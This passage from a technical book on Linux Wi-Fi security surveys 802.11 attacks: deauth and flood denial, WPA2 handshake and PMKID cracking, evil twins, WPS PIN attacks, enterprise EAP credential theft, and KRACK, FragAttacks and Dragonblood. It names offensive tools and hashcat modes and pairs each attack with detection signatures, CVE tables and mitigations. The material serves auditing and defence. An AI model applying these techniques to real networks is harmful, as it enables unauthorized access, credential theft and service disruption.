because the frame is accepted on its face. The only real fix is cryptographic:
PMF authenticates Deauth/Disassoc so a forged one is dropped.

**Floods.** `mdk4` generates the other denial variants: authentication floods
(`mdk4 a` — exhaust the AP's state table), beacon/SSID floods (`mdk4 b` —
hundreds of fake BSSIDs, which also confuses scanners and some drivers), and
probe/association floods. These are stress tests for your own WIDS and AP, not
covert attacks — they are extremely loud.

**CSA and Quiet-IE abuse.** A spoofed **Channel Switch Announcement** element
(normally used for DFS radar evacuation, §3.3) can herd clients onto an
attacker-chosen channel — often an evil twin's; a spoofed **Quiet** element can
silence a channel. Both ride in beacons/action frames and, unprotected, are
accepted. PMF protects the action-frame vector.

**RF jamming** is physical-layer denial — a wideband noise source or a crafted
CTS-to-self storm reserving the medium. It is *not* a Linux software capability
on a standard card (firmware/regulatory limits forbid it) and it is illegal to
operate outside a shielded lab. Detection is by spectrum/noise-floor monitoring,
not frame analysis.

**Mitigation.** `ieee80211w=2` (PMF required) on the AP and `pmf=2` on clients
(§9.6, §12) neutralizes deauth, disassoc and CSA/Quiet action-frame spoofing.
`disassoc_low_ack=1` and management-frame rate limiting blunt floods; WPA3 and
6 GHz mandate PMF, which is the durable answer.

## 18.3 Handshake capture and offline cracking

**WPA2-PSK: capture then crack.** The 4-way handshake (§9.5) derives the PTK
from the PMK (= the passphrase, via PBKDF2 with the SSID as salt) plus the two
nonces and MACs — all of which travel in the clear in EAPOL messages 1–2. An
attacker who captures the handshake can test candidate passphrases **offline**:
derive each PMK, derive the PTK, check the MIC on message 2/3. No further radio
contact is needed. A deauth (§18.2) is the usual way to *force* a handshake by
making a connected client reconnect while `airodump-ng` (§19.2) records.

**The PMKID attack (2018, Steube).** For an AP with PMKID caching (common with
802.11r/roaming), the AP volunteers the PMKID in message 1 of the handshake —
*before any client joins*. `hcxdumptool` (§19.2) requests it; one association
attempt yields a crackable hash with **no client and no deauth**. The result is
cracked with `hashcat -m 22000` (the unified PMKID+EAPOL mode) or `-m 16800`
(PMKID-only legacy). This is quieter than the classic capture.

**Cracking.** The captured material is converted to hashcat's `22000` format
(`hcxpcapngtool`, §19.4) or cracked directly with `aircrack-ng` (dictionary/
mask) or `hashcat`/`john` on a GPU. `cowpatty` and the historic `pyrit`
(GPU/PMK pre-computation; largely unmaintained) are earlier dictionary tools.
Success depends entirely on passphrase weakness — a long random PSK is not
crackable in practice.

**WEP (historical).** WEP's RC4 keystream reuse leaks the key statistically. The
FMS (2001), KoreK and PTW (2007) attacks recover a 104-bit key from enough IVs;
`aireplay-ng` ARP-replay/chopchop/fragmentation (§19.3) manufactures the traffic
to collect IVs fast, and `aircrack-ng` recovers the key in seconds to minutes.
WEP has no CVE — it is a dead design; its presence on a network is itself the
finding.

::: note
**Why SAE (WPA3) defeats offline cracking.** WPA3-Personal replaces the PSK
step with **SAE** (Dragonfly), a password-authenticated key exchange run in the
Authentication frames *before* association. A captured SAE exchange carries no
offline-verifiable function of the password: each guess requires a fresh, live
protocol run with the AP (online, rate-limitable, detectable). Dictionary and
PMKID attacks simply **do not apply** to a correctly implemented, PMF-protected
SAE network. The residual risk is implementation side channels — Dragonblood
(§18.7), now patched. This is the single biggest reason to move to WPA3.
:::

**Detection.** The capture itself is passive and invisible; what you see is the
*precursor* deauth burst, or (for PMKID) an EAPOL/association from an unknown
client to your AP. `wifi-ids.sh` (§19.9) flags the deauth burst.

## 18.4 Rogue AP, evil twin and MITM

**Evil twin.** The attacker runs an AP advertising a target's SSID (and often
its BSSID), on a stronger signal or a cleared channel (herded there by deauth or
CSA, §18.2), so clients roam to it. With an open or cloned-credential portal the
attacker then performs MITM. Stood up with `hostapd` + a captive portal,
`airbase-ng`, `hostapd-mana`, `wifiphisher` or `Fluxion` (§19.6).

**KARMA / MANA.** Clients probe for remembered SSIDs. A **KARMA** AP answers
*every* probe, so a device auto-joins a network it "knows." Modern clients
randomize and suppress directed probes, so the **MANA** refinement (hostapd-mana)
and loud-mode tricks were added to coax them. Detection: one radio responding as
many SSIDs; a probe-response storm.

**Captive-portal credential phishing.** `wifiphisher` automates evil-twin +
fake firmware/login page to harvest the PSK or web credentials; `Fluxion`
couples an evil twin with a deauth of the real AP and a portal that validates
the entered PSK against a captured handshake.

**Enterprise rogue (preview of §18.6).** An evil twin that offers your 802.1X
SSID with `hostapd-wpe`/`eaphammer` captures the client's EAP (MSCHAPv2)
identity and challenge/response for offline cracking — the enterprise analogue
of handshake capture.

**Mitigations.** On managed clients, **validate the server certificate** for
enterprise and never auto-join open SSIDs. **OWE** (Opportunistic Wireless
Encryption, "enhanced open") encrypts open networks and, with its transition
mode's caveats, raises the bar for passive evil twins. **PMF** stops the deauth/
CSA herding that makes evil twins effective. **802.11r (Fast Transition)** key
hierarchies must be deployed carefully — an over-the-DS FT handshake exposes the
PMK-R1 distribution, and an attacker-controlled rogue that participates in FT
roaming can be used to harvest material; require PMF and restrict FT to trusted
mobility domains. Operationally, a WIDS (§18.8) that alerts on a known SSID
appearing on a new BSSID/channel is the practical detector.

## 18.5 WPS attacks

**Wi-Fi Protected Setup** lets a user join with an 8-digit PIN or a push button.
Two weaknesses make the PIN catastrophic:

- **Online brute force (Viehböck, 2011 — CVE-2011-5053, US-CERT VU#723755).**
  The PIN is validated in two halves and the last digit is a checksum, so the
  effective keyspace is ~11,000, not 10⁸. An external registrar that reads the
  EAP-NACK responses recovers the PIN in hours. Tool: `reaver` (§19.7); `wash`
  enumerates WPS-enabled APs.
- **Pixie-Dust / offline attack (Bongard, 2014).** Several chipsets generate the
  Diffie-Hellman nonces (E-S1/E-S2) with weak or zero entropy, so the registrar
  can be computed **offline** from a single exchange in seconds. Tool:
  `pixiewps`, driven by `reaver --pixie-dust` or `bully` (§19.7). There is **no
  single umbrella CVE**; it is a family of vendor-specific weak-RNG defects
  (Ralink/MediaTek, Broadcom, Realtek), tracked per vendor.

**AP-lockout bypass.** Many APs lock WPS after a burst of failed PINs — the
intended defense against Reaver. Attackers counter with rate-limiting (slow the
PIN rate below the lockout threshold) or by power-cycling/deauth tricks that
reset some firmware's lockout state, so lockout is not a reliable control.

**Mitigation.** Disable WPS (`wps_state=0`, §12). If it must stay, use
push-button only, enforce a long, non-resettable lockout after failed PINs, and
prefer hardware with proper nonce entropy. Detection: repeated WPS registrar
(EAP-WSC) exchanges — a WIDS signature (§18.8).

## 18.6 Enterprise and EAP attacks

WPA2/WPA3-Enterprise uses 802.1X/EAP with a RADIUS server. The attacks target
the client's trust decisions, not the crypto:

- **Credential theft via rogue authenticator.** `hostapd-wpe` and `eaphammer`
  (§19.6) run a rogue AP + RADIUS that offer the target SSID. A client that does
  **not validate the server certificate** (or validates it loosely) completes
  enough of PEAP/EAP-TTLS/EAP-MSCHAPv2 to leak the username and a crackable
  MSCHAPv2 challenge/response, cracked offline (`hashcat -m 5500`) or relayed.
- **PEAP/GTC downgrade.** `eaphammer` can induce a client to fall back to a
  weaker inner method (e.g. EAP-GTC) that sends the password in cleartext to the
  rogue server.
- **EAP relay.** Rather than crack, relay the client's inner authentication to
  the real RADIUS in real time.
- **Online password spray (air-hammer).** `air-hammer` sprays one password
  across many usernames over 802.1X (horizontal brute force) against a real AP —
  useful where lockout is per-account.

**hostapd/EAP-pwd and RADIUS CVEs of note.** EAP-pwd in older hostapd/
wpa_supplicant carried the Dragonblood side channels and two DoS bugs
(CVE-2019-9495 cache side channel; CVE-2019-11555 fragment-reassembly NULL
dereference, fixed in 2.8). At the RADIUS layer, **BlastRADIUS**
(CVE-2024-3596) lets a man-in-the-middle on the RADIUS path forge an
Access-Accept/Reject/Challenge by exploiting an MD5 chosen-prefix collision on
the Response Authenticator (RFC 2865) — it is a *RADIUS protocol* flaw, not a
Wi-Fi one, but it undermines 802.1X where RADIUS traffic is reachable; the fix
is `Message-Authenticator` enforcement and RADIUS-over-TLS (RadSec).

**Mitigations.** Enforce **server-certificate validation** with a pinned CA and
expected server name on every client (the single most important control);
prefer certificate-based **EAP-TLS** over password EAP; deploy PMF; require
`Message-Authenticator` / RadSec for BlastRADIUS; and use `crEAP`-style audits
to find clients that will talk to any server. `hostapd-wpe` is itself a
defensive audit tool for exactly this.

## 18.7 Protocol and implementation attacks

These exploit flaws in the standard or in stack/firmware implementations rather
than weak passwords. All are **patched in current Linux (7.3) and firmware** —
the finding is an *unpatched* stack. CVEs are consolidated in §18.9.

**KRACK — Key Reinstallation Attacks (Vanhoef, 2017).** By blocking and
replaying handshake messages, an attacker forces a client (or AP) to reinstall
an already-in-use key, resetting the nonce/replay counter and enabling
decryption/replay/forgery. Ten CVEs cover the variants:
CVE-2017-13077/13078/13079 (4-way PTK/GTK/IGTK reinstall), -13080/13081 (group
key handshake), -13082 (802.11r FT reassociation — the AP-side variant), -13084
(PeerKey STK), -13086 (TDLS TPK), -13087/13088 (WNM Sleep Mode GTK/IGTK).
mac80211/wpa_supplicant fixed it in 2017.

**FragAttacks (Vanhoef, 2021).** Three *design* flaws in 802.11 aggregation and
fragmentation — CVE-2020-24588 (A-MSDU "is-aggregated" flag not authenticated),
CVE-2020-24587 (fragments reassembled across different keys — mixed-key),
CVE-2020-24586 (fragment cache not cleared on (re)connect) — plus a family of
widespread *implementation* flaws CVE-2020-26139…26147 (accepting plaintext
frames, EAPOL forwarding from unauthenticated senders, mishandling fragmented/
mixed frames). Several let an attacker inject plaintext or exfiltrate. Vanhoef
ships a **test suite** to check a device (§19.8).

**Dragonblood (Vanhoef & Ronen, 2019).** Side channels and DoS in early SAE/
EAP-pwd: CVE-2019-9494 (SAE timing/cache side channel leaking password
information from the hunting-and-pecking loop), CVE-2019-9496 (SAE confirm
DoS/crash in hostapd/wpa_supplicant ≤ 2.7), CVE-2019-9495/9497/9498/9499
(EAP-pwd cache side channel, reflection, invalid-curve), plus CVE-2019-13377
(Brainpool-curve timing leak). Mitigation: patched hostapd/wpa_supplicant and
constant-time hash-to-curve (SAE-H2E); the downgrade/DoS variants are tracked as
CERT VU#871675.

**Kr00k (ESET, 2019 — CVE-2019-15126).** Certain Broadcom/Cypress chips, on
disassociation, flush the TX buffer encrypted with an **all-zero temporal key**,
disclosing a few frames. Fixed in firmware/driver; vendor-specific.

**Power-save / queue frame injection (Vanhoef & Schepers, 2023 —
CVE-2022-47522).** An attacker spoofs the victim's MAC, puts it into power-save
at the AP so frames queue, then forces the AP to remove the victim's pairwise
key (e.g. via re-association) so the queued frames are flushed under a new or no
key — intercepting traffic. This is the "Framing Frames" / queue class
(related: SSID-confusion and MacStealer, same research line). It is a
*specification* flaw (802.11 through 802.11ax); mitigation is in updated stacks
plus PMF/SA-Query.

**Kernel mac80211/driver CVEs.** The stack itself has had remote bugs reachable
by injected frames. The October 2022 mac80211 set (reported by S. Huster) is the
canonical example: **CVE-2022-42719** (use-after-free parsing a multi-BSSID
element, Linux 5.2–5.19.16), and the companion advisory CVEs **CVE-2022-41674**
(buffer overflow in multi-BSSID handling), **CVE-2022-42720** (BSS refcount
use-after-free), **CVE-2022-42721** (BSS list corruption) and **CVE-2022-42722**
(P2P beacon-protection NULL deref/DoS). These are remote-crash / possible-RCE by
a nearby attacker and are **patched in current Linux (7.3)** — the control is
keeping the kernel current.

**Fuzzing and the defender's side.** The modern way to *find* such bugs is
fuzzing the stack:

- **syzkaller** drives `mac80211`/`cfg80211` through `mac80211_hwsim` in the
  kernel's CI — the primary source of upstream Wi-Fi fixes today (§19.8, §22).
- **owfuzz** fuzzes 802.11 frames over the air (and against hwsim);
  **wifuzzit** is the historic predecessor.
- Vanhoef's **FragAttacks** and **Dragonblood** test tools double as
  conformance checks for your own gear.

Because these parse hostile frames from the air (§12), keeping the **kernel,
driver and firmware current** is the control that closes this entire family.

## 18.8 Detecting intrusions on Linux (blue team)

You cannot see a purely passive sniffer, nor off-channel activity you are not
listening to. What you *can* detect, on the host or with a monitor-mode sensor,
is the **active** footprint, from three sources:

| Source | Sees |
|---|---|
| **nl80211 events** (`iw event`, or a netlink listener) | your own interface's deauth/disassoc (with reason code), connect/roam, scan results — the host-side view |
| **Monitor-mode capture** (radiotap) | all management frames on a channel: deauth floods, beacon floods, rogue SSIDs/BSSIDs, association storms, WPS exchanges |
| **Scan comparison** | repeated `iw scan` against a baseline: new BSSIDs for known SSIDs (evil twin), channel/security changes |

**Signatures worth alerting on**, mapped to §18.1:

- **Deauth/disassoc flood** — more than a few per second on a channel, especially
  spoofing a known BSSID; the classic precursor to a handshake capture. On a PMF
  network these should essentially never appear unprotected.
- **Evil twin** — a known SSID on a **second BSSID**, a different channel, or with
  a changed RSN/security element or signal signature.
- **Beacon/SSID flood** — an implausible number of distinct SSIDs/BSSIDs from one
  radio.
- **Association/auth flood** — a surge of new, often randomized, client MACs.
- **WPS brute force** — repeated WPS (EAP-WSC) registrar exchanges.
- **Rogue enterprise AP** — an unexpected AP offering your 802.1X SSID.
- **CSA/Quiet injection** — channel-switch/quiet elements from an unexpected
  source.

**The repo's detectors.** Three dependency-light tools implement these and are
listed in Chapter 21 (code) and §19.9 (as tools):

- `wifi-ids.sh` — a monitor-mode detector: flags deauth floods, beacon floods and
  auth/assoc storms from live `tcpdump` capture; pipes to `logger`/journald.
- `wifi-monitor.py` — watches `iw` scan results over time and raises evil-twin,
  security-downgrade and channel-move alerts against a learned baseline (no
  monitor hardware needed).
- `wifi-audit.sh` — audits the *local* configuration (PMF, WPS, regulatory, MAC
  randomization, WPA3) against the Chapter 12 hardening guidance.

**Standing sensors.** A dedicated monitor adapter hopping channels turns the
capture tools of §19 into a WIDS sensor. **Kismet** does this out of the box
(channel hopping, logging, alerts, web UI) and is the pragmatic choice;
**nzyme** is a purpose-built WIDS/WIPS with a server/console model;
`tshark -q -z expert` surfaces protocol anomalies from a capture. Feed any of
these to journald/`auditd`/a SIEM, and log `hostapd`/`wpa_supplicant` events.

::: note
**Management-frame protection is the structural fix.** Detection is best-effort
and evadable. The durable defenses are: **WPA3 + PMF required** (kills deauth
and offline PSK cracking), **WPS disabled**, **strong/random PSK or 802.1X with
cert validation**, **patched kernel/driver/firmware** (KRACK, FragAttacks,
Kr00k, Dragonblood), **OWE for open networks** (mind transition-mode downgrade),
and **MAC randomization** on clients. Detect what remains; prevent the rest
(§9.6, §12).
:::

## 18.9 Master matrix: tool → attack class → CVE → mitigation

The consolidated map, by attack class. Tool details and versions are in Chapter
19; the mitigation column points at the hardening controls of §9.6/§12. For the
same data indexed by **protocol and CVE** (with affected versions), see the
by-protocol reference and its CVE table in §18.10.

| Attack class | Primary tool(s) (Ch.19) | CVE / reference | Durable mitigation |
|---|---|---|---|
| Deauth / disassoc flood | aireplay-ng, mdk4 | design (no CVE); PMF 802.11w | PMF required (`ieee80211w=2`) |
| Auth / beacon / assoc flood | mdk4 | design (DoS) | PMF, `disassoc_low_ack`, rate limit |
| CSA / Quiet-IE abuse | mdk4, Scapy | design | PMF (protects action frames) |
| WPA2 handshake crack | airodump-ng + aircrack-ng/hashcat | design (weak PSK) | WPA3-SAE; long random PSK |
| PMKID attack | hcxdumptool + hashcat (22000/16800) | design (PMKID caching) | WPA3-SAE; PMF; strong PSK |
| WEP key recovery | aireplay-ng + aircrack-ng | FMS/KoreK/PTW (no CVE) | retire WEP entirely |
| Evil twin / KARMA / MANA | hostapd-mana, wifiphisher, Fluxion, airbase-ng | design | OWE, PMF, cert validation, WIDS |
| Captive-portal phish | wifiphisher, Fluxion | design | user training; 802.1X; WIDS |
| WPS online PIN | reaver, wash | CVE-2011-5053, VU#723755 | disable WPS |
| WPS Pixie-Dust | pixiewps (via reaver/bully) | vendor weak-RNG (no umbrella CVE) | disable WPS; fixed firmware |
| Enterprise EAP cred theft | hostapd-wpe, eaphammer, crEAP | design (client trust) | validate server cert; EAP-TLS |
| KRACK | wpa_supplicant test / krackattacks scripts | CVE-2017-13077…13088 | patch stack (fixed 2017) |
| FragAttacks | fragattacks test suite | CVE-2020-24586/24587/24588, 26139…26147 | patch kernel/driver/firmware |
| Dragonblood | dragonblood test tools | CVE-2019-9494/9495/9496/9497/9498/9499, 13377 | patch hostapd/wpa_supplicant; SAE-H2E |
| Kr00k | kr00k test scripts | CVE-2019-15126 | patch firmware/driver |

## 18.10 Authentication-protocol weaknesses and CVEs (by protocol)

§18.2–§18.7 are organized by attack *goal*; this section indexes the same
ground by **authentication/encryption protocol**, with the concrete exploit, the
CVE IDs, the affected versions, and the fix — the reference a defender uses to
decide "am I exposed, and what patches it." The consolidated CVE table closes
the section. CVE IDs and affected-version claims here were checked against the
MITRE/NVD records and the researchers' advisories while writing this edition;
items that could not be confirmed to a single CVE are marked *no umbrella CVE*.

![Figure 18.2: authentication/encryption protocols, their attacks, the CVEs and the fixes](diagrams/ch18-auth-cve-map.svg)

### 18.10.1 WEP (RC4) — a dead design

WEP encrypts with RC4 under a 40/104-bit key concatenated with a 24-bit IV. The
IV is too short (it repeats), and the per-packet key is linearly related to the
IV, so the keystream leaks the key statistically. **FMS** (Fluhrer–Mantin–Shamir,
2001) exploits weak IVs; **KoreK** (2004) adds many more correlations; **PTW**
(Pyshkin–Tews–Weinmann, 2007) cuts the required IVs to tens of thousands.
**Chopchop** and **fragmentation** attacks let an attacker decrypt or forge a
packet *without* the key, then **ARP-replay** injection manufactures traffic to
harvest IVs quickly. `aircrack-ng` performs the statistical recovery;
`aireplay-ng` the injection. There is **no CVE** — WEP is a broken standard, not
a bug. Fix: do not run WEP; its mere presence is the finding.

### 18.10.2 WPA / TKIP — Michael, Beck–Tews, Hole196

TKIP was the WPA stopgap over WEP hardware: still RC4, but with per-packet key
mixing, a 48-bit TSC, and the **Michael** MIC (weak, with MIC-failure
countermeasures). **Beck–Tews** (2008) and the faster **Ohigashi–Morii** (2009)
abuse the MIC countermeasures and the QoS channels to decrypt short packets and
inject a few forged ones (e.g. ARP) — without recovering the PMK. **Hole196**
(2010) is a design limitation: any holder of the group temporal key (GTK) can
forge broadcast/multicast frames to other clients (insider attack). All are
*design* issues with **no umbrella CVE**. Fix: disable TKIP; use CCMP/GCMP
(WPA2/WPA3) only. TKIP is deprecated in 802.11 and disallowed with HT/VHT rates.

### 18.10.3 WPS — online brute force and Pixie-Dust

See §18.5 for mechanics. **Online PIN brute force** (Viehböck, 2011):
**CVE-2011-5053** / US-CERT **VU#723755** — an external registrar leaks PIN
correctness through EAP-NACK, collapsing the keyspace to ~11,000; tool `reaver`,
recon `wash`. **Pixie-Dust / offline** (Bongard, 2014): weak E-S1/E-S2 nonce
generation on several chipsets (Ralink/MediaTek, Broadcom, Realtek) lets the PIN
be computed offline from one exchange; tool `pixiewps` (via `reaver -K` or
`bully`). **No single umbrella CVE** — it is a family of vendor weak-RNG defects.
Fix: disable WPS (`wps_state=0`); if kept, push-button only + hardened lockout.

### 18.10.4 WPA2 4-way handshake — KRACK

The 4-way handshake (§9.5) is vulnerable to **key reinstallation** (Vanhoef,
2017): replaying a handshake message makes a peer reinstall an in-use key,
resetting the nonce/replay counter and enabling replay, decryption and (for
TKIP/GCMP) forgery. The **all-zero-key** variant hit some clients (notably
`wpa_supplicant` 2.4–2.6 on Android/Linux, which installed an all-zero TK on
retransmitted msg 3). The ten CVEs:

| CVE | Reinstalled key / vector |
|---|---|
| CVE-2017-13077 | 4-way handshake: pairwise key (PTK-TK) |
| CVE-2017-13078 | 4-way handshake: group key (GTK) |
| CVE-2017-13079 | 4-way handshake: integrity group key (IGTK) |
| CVE-2017-13080 | group-key handshake: GTK |
| CVE-2017-13081 | group-key handshake: IGTK |
| CVE-2017-13082 | 802.11r FT: PTK-TK on a replayed Reassociation Request |
| CVE-2017-13084 | PeerKey handshake: STK |
| CVE-2017-13086 | TDLS handshake: TPK |
| CVE-2017-13087 | WNM Sleep Mode Response: GTK |
| CVE-2017-13088 | WNM Sleep Mode Response: IGTK |

Affected: essentially all unpatched 802.11 stacks (client and AP). Fix:
`wpa_supplicant`/`hostapd` ≥ 2.7 (the 2017-10-16 patch set) and the
corresponding kernel/driver/firmware updates; **patched stacks are immune**.
PMF does not prevent KRACK (the handshake is the target), so patching is the
only fix.

### 18.10.5 WPA2 offline — dictionary and PMKID

No CVE: these exploit **weak passphrases**, not a code bug. Classic path:
capture the EAPOL 4-way handshake (`airodump-ng`, often after a deauth), then
crack offline (`aircrack-ng`, or convert and run `hashcat -m 22000`). **PMKID
attack** (Steube/hashcat, 2018): an AP with PMKID caching volunteers the PMKID in
EAPOL msg 1 with no client present; `hcxdumptool` captures it, `hcxpcapngtool`
converts to `22000`/`16800`, `hashcat` cracks it. Fix: long random PSK, or move
to **WPA3-SAE** (not offline-crackable) with PMF.

### 18.10.6 WPA3-SAE / Dragonfly — Dragonblood and why SAE resists cracking

SAE (Dragonfly) is a password-authenticated key exchange, so a captured exchange
is **not** offline-dictionary-attackable — each guess needs a live, rate-limited
run with the AP (§18.3). Its residual weaknesses are implementation side channels
and downgrades, collectively **Dragonblood** (Vanhoef & Ronen, 2019):

| CVE | Protocol | Weakness | Affected |
|---|---|---|---|
| CVE-2019-9494 | SAE | timing + cache side channel in hash-to-curve ("hunting and pecking") leaking password info | hostapd/wpa_supplicant ≤ 2.7 |
| CVE-2019-9496 | SAE | SAE confirm handling: DoS/crash (missing state check) | hostapd/wpa_supplicant ≤ 2.7 |
| CVE-2019-13377 | SAE (Brainpool) | timing side channel with Brainpool curves | pre-fix hostapd/wpa_supplicant |
| CVE-2019-9495 | EAP-pwd | cache side channel | ≤ 2.7 |
| CVE-2019-9497 | EAP-pwd | reflection attack | ≤ 2.7 |
| CVE-2019-9498 | EAP-pwd (server) | invalid-curve / auth bypass (hostapd) | ≤ 2.7 |
| CVE-2019-9499 | EAP-pwd (peer) | invalid-curve / server impersonation (wpa_supplicant) | ≤ 2.7 |
| CVE-2019-11555 | EAP-pwd | fragment-reassembly NULL deref (DoS) | < 2.8 |

The **downgrade** attacks (forcing WPA2 in a WPA2/WPA3-transition BSS, and the
SAE **group-downgrade**) and the SAE **resource-exhaustion DoS** are tracked as
CERT **VU#871675** (no CVE assigned to all variants). Follow-ups in FreeRADIUS:
CVE-2019-13456, CVE-2019-11234, CVE-2019-11235. Tools:
**dragonslayer** (EAP-pwd), **dragondrain** (SAE DoS), **dragontime** (timing)
and **dragonforce** (offline from leaked info). Fix: patched
hostapd/wpa_supplicant (≥ 2.8/2.9) with **SAE hash-to-element (SAE-H2E)**, which
is constant-time and removes the side channel; require PMF.

### 18.10.7 OWE (Enhanced Open) — downgrade and transition pitfalls

OWE (RFC 8110) gives unauthenticated encryption on "open" networks via a
Diffie-Hellman in the association. Its weak point is the **transition mode**: a
device offers both an open and an OWE BSS so legacy clients still work, but an
attacker can present only the open variant (or strip the OWE element) to force a
client onto **plaintext open** — a downgrade. No CVE (design/deployment). Fix:
where the client base allows, deploy **OWE-only** (no transition), and use PMF.

### 18.10.8 PMF / 802.11w — what it does and does not stop

Before PMF, Deauth/Disassoc and many Action frames are unauthenticated, enabling
the deauth/CSA/Quiet attacks of §18.2 (no CVE — design). **802.11w** authenticates
and encrypts these management frames and adds the **SA Query** procedure so a
spoofed (re)association cannot silently tear down a protected session. PMF
**stops**: forged deauth/disassoc, and spoofed robust Action frames (CSA/Quiet,
BlockAck). PMF **does not stop**: offline PSK cracking (use SAE), KRACK (patch),
WPS brute force (disable WPS), or the pre-association Authentication-frame flows
(SAE itself). Required in WPA3 and 6 GHz; optional (`ieee80211w=1`) or required
(`=2`) in WPA2. Fix/recommendation: `ieee80211w=2` everywhere it is supported.

### 18.10.9 Enterprise EAP and RADIUS

See §18.6. Credential theft via rogue authenticator and PEAP/GTC downgrade are
*trust* failures (no CVE); the notable code/protocol CVEs are the EAP-pwd ones
above (CVE-2019-9495/9497/9498/9499/11555) and **BlastRADIUS**
(**CVE-2024-3596**) — RADIUS Response-Authenticator forgery via MD5 chosen-prefix
collision (RFC 2865), fixed by `Message-Authenticator` enforcement / RadSec.
Tools: `hostapd-wpe`, `eaphammer`, `air-hammer`, `crEAP`. Fix: validate the
server certificate (pinned CA + name), prefer EAP-TLS, deploy PMF, harden RADIUS.

### 18.10.10 Cross-cutting 802.11 implementation CVEs

These are not tied to one AKM but enable or amplify auth attacks against any
protected network when unpatched:

- **FragAttacks (2021):** design — CVE-2020-24586 (fragment cache not cleared),
  CVE-2020-24587 (mixed-key reassembly), CVE-2020-24588 (A-MSDU flag not
  authenticated); implementation — CVE-2020-26139 … CVE-2020-26147 (accepting
  plaintext/fragmented/mixed frames, EAPOL forwarding). Fix: patched kernel/
  driver/firmware; test with the FragAttacks suite (§19.8).
- **Kr00k (2019):** CVE-2019-15126 — all-zero TK on buffered frames after
  disassoc (Broadcom/Cypress). Fix: firmware/driver patch.
- **Power-save queue / Framing Frames (2023):** CVE-2022-47522 — queued frames
  flushed under removed/new key. Fix: updated stack + PMF/SA-Query.
- **mac80211 kernel bugs (2022):** CVE-2022-42719 (+ CVE-2022-41674, -42720,
  -42721, -42722) — remote crash / possible RCE from injected frames. Fix:
  current kernel (fixed by 5.19.16; present in Linux 7.3).

### 18.10.11 Consolidated CVE table (CVE → protocol → attack → affected → fix → tool)

| CVE / ref | Protocol | Attack | Affected | Fix / mitigation | Tool |
|---|---|---|---|---|---|
| *(no CVE)* FMS/KoreK/PTW | WEP | statistical key recovery | all WEP | retire WEP | aircrack-ng, aireplay-ng |
| *(no CVE)* Beck–Tews / Ohigashi–Morii | WPA/TKIP | MIC/QoS decrypt+inject | TKIP | disable TKIP (use CCMP) | tkiptun-ng |
| *(no CVE)* Hole196 | WPA2 (GTK) | insider group-key forgery | all | network segmentation; PMF | mdk4/scapy |
| CVE-2011-5053 / VU#723755 | WPS | online PIN brute force | WPS ext. registrar | disable WPS | reaver, wash |
| *(no umbrella CVE)* Pixie-Dust | WPS | offline PIN from weak nonce | vendor chipsets | disable WPS; fixed FW | pixiewps, bully |
| CVE-2017-13077…13088 | WPA2 4-way/FT/TDLS/WNM | KRACK key reinstallation | stacks < 2.7 patch | hostapd/wpa_supplicant ≥ 2.7 | krackattacks scripts |
| *(no CVE)* dictionary/PMKID | WPA2-PSK | offline crack | weak PSK | WPA3-SAE; long PSK | airodump/hcxdumptool + hashcat |
| CVE-2019-9494 | WPA3-SAE | timing+cache side channel | ≤ 2.7 | patch; SAE-H2E | dragontime, dragonforce |
| CVE-2019-9496 | WPA3-SAE | SAE confirm DoS | ≤ 2.7 | patch | dragondrain |
| CVE-2019-13377 | WPA3-SAE (Brainpool) | timing side channel | pre-fix | patch; SAE-H2E | dragontime |
| CVE-2019-9495/9497/9498/9499 | EAP-pwd | cache/reflection/invalid-curve | ≤ 2.7 | patch (≥ 2.8) | dragonslayer |
| CVE-2019-11555 | EAP-pwd | fragment NULL-deref DoS | < 2.8 | patch (≥ 2.8) | — |
| CVE-2024-3596 | RADIUS (802.1X) | BlastRADIUS response forgery | RFC 2865 UDP | Message-Authenticator / RadSec | — |
| CVE-2020-24586/24587/24588 | 802.11 frag/aggr | FragAttacks design flaws | unpatched stacks | patch kernel/FW | fragattacks suite |
| CVE-2020-26139…26147 | 802.11 impl | FragAttacks plaintext/mix | unpatched stacks | patch kernel/FW | fragattacks suite |
| CVE-2019-15126 | 802.11 (chip) | Kr00k all-zero TK | Broadcom/Cypress | FW/driver patch | kr00k scripts |
| CVE-2022-47522 | 802.11 power-save | queue frame interception | ≤ 802.11ax | updated stack + PMF | — |
| CVE-2022-42719 (+41674/42720/42721/42722) | mac80211 (kernel) | injected-frame UAF/overflow | Linux 5.2–5.19.x | kernel ≥ 5.19.16 (7.3 ok) | — |

## 18.11 A timeline of Wi-Fi attack research

| Year | Milestone | Class / reference |
|---|---|---|
| 1997 | WEP standardized (RC4, 24-bit IV) | design debt |
| 2001 | **FMS** key-recovery on WEP (Fluhrer/Mantin/Shamir) | WEP statistical |
| 2004–07 | **KoreK**, then **chopchop** and **PTW** speed WEP recovery | WEP; aircrack-ng |
| 2008 | TKIP **Beck–Tews** partial attack | WPA/TKIP |
| 2011 | **WPS PIN** online brute force (Viehböck) | CVE-2011-5053 |
| 2014 | **Pixie-Dust** offline WPS (Bongard) | vendor weak-RNG |
| 2017 | **KRACK** key reinstallation (Vanhoef) | CVE-2017-13077…13088 |
| 2018 | **PMKID** clientless capture (Steube/hashcat) | hashcat 16800/22000 |
| 2019 | **Dragonblood** SAE/EAP-pwd; **Kr00k** all-zero TK | CVE-2019-9494…; CVE-2019-15126 |
| 2021 | **FragAttacks** aggregation/fragmentation | CVE-2020-24586/24587/24588, 26139… |
| 2022 | **mac80211** remote injected-frame bugs (Huster) | CVE-2022-42719/41674/42720/42721/42722 |
| 2023 | **Framing Frames** power-save queue / MacStealer (Vanhoef & Schepers) | CVE-2022-47522 |
| 2024 | **BlastRADIUS** RADIUS response forgery (affects 802.1X) | CVE-2024-3596 |
| 2020s | **syzkaller/hwsim** continuous kernel fuzzing finds mac80211/cfg80211 bugs | ongoing upstream fixes |

The arc is clear: each generation closed the previous class structurally (WEP→
WPA2 killed IV attacks; WPA3-SAE killed offline PSK cracking; PMF killed deauth),
and the frontier moved to **implementation** bugs — which is why patched
firmware and continuous fuzzing now matter more than any single protocol choice.


# 19. Capture and Injection Tooling

This chapter is the **tool catalog**: the software a defender, auditor or
researcher uses to scan, capture, inject, crack, impersonate, fuzz and detect on
802.11 — the Wi-Fi counterpart to the cyber-tooling list of the Bluetooth
edition. Chapter 18 describes the *attacks and their detection*; here each tool
gets purpose, inputs/outputs, typical command lines, what it **needs**
(hardware/monitor/injection/privilege), its package or source, and the
**detection/mitigation** it bears on. The injection *mechanics* (monitor VIF +
radiotap TX) are in Chapter 17; the frame formats in Chapter 8; this chapter does
not repeat them.

![Figure 19.1: the auditing tool pipeline — recon, capture, inject/crack, and detect](diagrams/ch19-tool-pipeline.svg)

::: note
